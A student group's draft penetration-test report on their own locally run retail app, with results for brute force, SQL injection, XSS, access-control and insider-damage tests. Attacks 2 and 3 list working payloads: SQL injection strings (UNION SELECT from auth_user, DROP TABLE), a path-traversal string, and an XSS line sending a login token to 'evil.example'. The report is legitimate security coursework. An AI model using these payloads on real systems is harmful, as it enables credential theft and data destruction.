# Attacker Report: RetailShield AI

> **Draft.** Fill in the parts marked **[ ]**. After you run the attack program on your own PC, replace the example results with your own `attack_results_....md` table and your own screenshots.

| | |
|---|---|
| Course | Enterprise Systems, BSIT F23 |
| Group | **[Group No.]**, **[member names]** |
| Target system | RetailShield AI (our own copy) **[+ assigned group's system, if required]** |
| Date of test | **[date]** |
| Tool | `attack/retailshield_attack.py` (Python, written by our group, standard library only) |

## 1. Scope and rules

* We attacked only **our own system** (and **[assigned group]**, with their permission), running on **our own PC/VM**.
* All data was **dummy data** created by `python manage.py reset_demo`. There were no real customers, prices or passwords.
* The tool refuses to run against any internet address. It only allows `localhost`, or a private lab VM when started with `--lab`.
* We followed PECA 2016: we did not touch any system or data we were not authorised to test.

## 2. Test environment

| Item | Value |
|---|---|
| OS | Windows 11 |
| Backend | Django 6.1 + Django REST Framework, SQLite, `http://127.0.0.1:8000` |
| Frontend | React + Vite, `http://localhost:5173` |
| Attacker accounts | `lahore_staff` (normal staff), `islamabad_admin` (branch admin), plus no account at all |
| Victim account for password guessing | `karachi_staff` |

## 3. How to repeat the attack

```
cd C:\Users\hp\RetailShield\attack
python retailshield_attack.py            # attacks 1 to 4
python retailshield_attack.py --damage   # attack 5 (changes dummy data, make a backup first)
```

## 4. Attacks

### Attack 1: Password guessing (brute force)

* **Goal:** find the password of `karachi_staff` by trying a list of common passwords.
* **Method:** 8 login requests to `POST /api/login/`. The real password is number 7 in the list.
* **Result:**
  * Tries 1 to 5 got "Wrong username/email or password."
  * From try 6 on, the server answered **429 "Too many failed attempts. Try again in 15 minutes."**
  * Even the correct password (try 7) was refused.
* **Verdict: BLOCKED.**
* **Evidence:** results table rows 1 to 8, and screenshot `3_logs_bruteforce.png`.

### Attack 2: SQL injection

* **Goal:** log in without a password, or make the product search return other branches' data (or delete a table).
* **Payloads:**
  * In the login box: `' OR '1'='1' --`, `admin' --`, `" OR ""="`
  * In the search box: `' OR 1=1 --`, `%' OR branch_id<>0 --`, `' UNION SELECT username, password ... FROM auth_user --`, `'; DROP TABLE inventory_product; --`
* **Result:**
  * Every login try was refused.
  * Every search returned **0 rows**, with no server error and no other-branch rows.
  * The products table was still there afterwards.
* **Verdict: BLOCKED.**

### Attack 3: Cross-site scripting (XSS)

* **Goal:** save JavaScript inside a product name or profile name, so it runs in the browsers of other users (and steals their login token).
* **Payloads:**
  * `<script>alert('hacked')</script>`
  * `<img src=x onerror=alert(document.cookie)>`
  * `<svg onload=fetch('http://evil.example/'+localStorage.token)>`
* **Result:**
  * Every payload got **400: "The characters < and > are not allowed."** Nothing was saved.
  * The server also sends a `Content-Security-Policy: script-src 'self'` header.
* **Verdict: BLOCKED.**

### Attack 4: Broken access control (cross-branch and role)

* **Goal:** as normal staff user `lahore_staff`, read, change or sell other branches' data, and use admin-only functions.
* **Tests:**
  1. Calling the API with no login, and with a fake token.
  2. Guessing about 100 product ids (IDOR).
  3. Changing and deleting another branch's product.
  4. Selling another branch's product.
  5. Buying a Rs 220 item for **Rs 1** by sending a fake `unit_price`.
  6. Calling admin URLs directly: create a super admin, create a branch, read the audit logs, list, make and restore backups (including a path trick, `../../backend/db.sqlite3`), and add a supplier.
* **Result:**
  * Every request was refused with 401, 403, 404 or 400.
  * The fake price was ignored: the server charged the real Rs 220.
* **Verdict: BLOCKED.**

### Attack 5: Insider damage with a stolen password (attack then restore)

* **Scenario:** an attacker has stolen the password of `islamabad_admin`. This user is allowed to edit Islamabad stock.
* **Method:** `--damage` sets the stock of all 24 Islamabad products to 0 and their price to Rs 1.00.
* **Result:**
  * The damage succeeded. This is expected, because a real password is real access.
  * This attack tests whether the **defender** can detect it and recover. See the Defender Report.
* **Evidence:** `1_damage_products.png` and `2_logs_attack.png`.

## 4b. Attack 6: the online shop (customer account)

* **Goal:** a registered customer tries to reach staff pages, read or cancel other customers' orders, and pay less than the real price.
* **How:** log in as `ali_raza` and call the API directly:
  * staff APIs (products, users, orders, payments, reports, security center)
  * guess order ids 1-80 and cancel someone else's order
  * add `"price": "1.00"` to the cart and `"total": "1.00"` to checkout
  * quantities -5 and 100000
  * check out to another customer's address id
* **Result:** all 12 tests were blocked.
  * Staff APIs return 403.
  * Other customers' orders return 404.
  * The order was charged the real price, and the fake price was ignored.
  * Bad quantities and other customers' addresses return 400.

## 5. Summary

| Attack | Tests | Blocked | Result |
|---|---|---|---|
| 1. Password guessing | 8 | 8 | Account locked after 5 tries |
| 2. SQL injection | 9 | 9 | ORM parameters, 0 rows, no errors |
| 3. XSS | 5 | 5 | `<` and `>` refused, CSP header |
| 4. Access control | 15 | 15 | Server-side branch and role checks |
| 6. Online shop (customer) | 12 | 12 | Customer token refused on staff APIs, other orders 404, server-side prices |
| 5. Insider damage | 1 | n/a | Detected in logs and recovered by restore |
| **Total (attacks 1-4 and 6)** | **49** | **49** | |

> Paste your own results table here (from `attack_results_<date>_<time>.md`).

## 6. Weakness we found during testing (and fixed)

* **What we found:** during attack 5, we restored the backup after the attack. The restore also brought back the old copy of the user table. The attacker's account came back **active**, with its **old password**, and the attacker's old login token worked again.
* **How it was fixed (Step 16):** a restore now keeps every user's *current* password and active/blocked status, and logs everyone out.
* **Re-test:** after a restore the attacker gets 401 (token rejected) and cannot log in (400).

## 7. Conclusion

49 of 49 automated attacks were blocked. The one successful action (stolen password) was detected in the audit log, the account was disabled, and the data was recovered from a verified backup without losing the evidence.
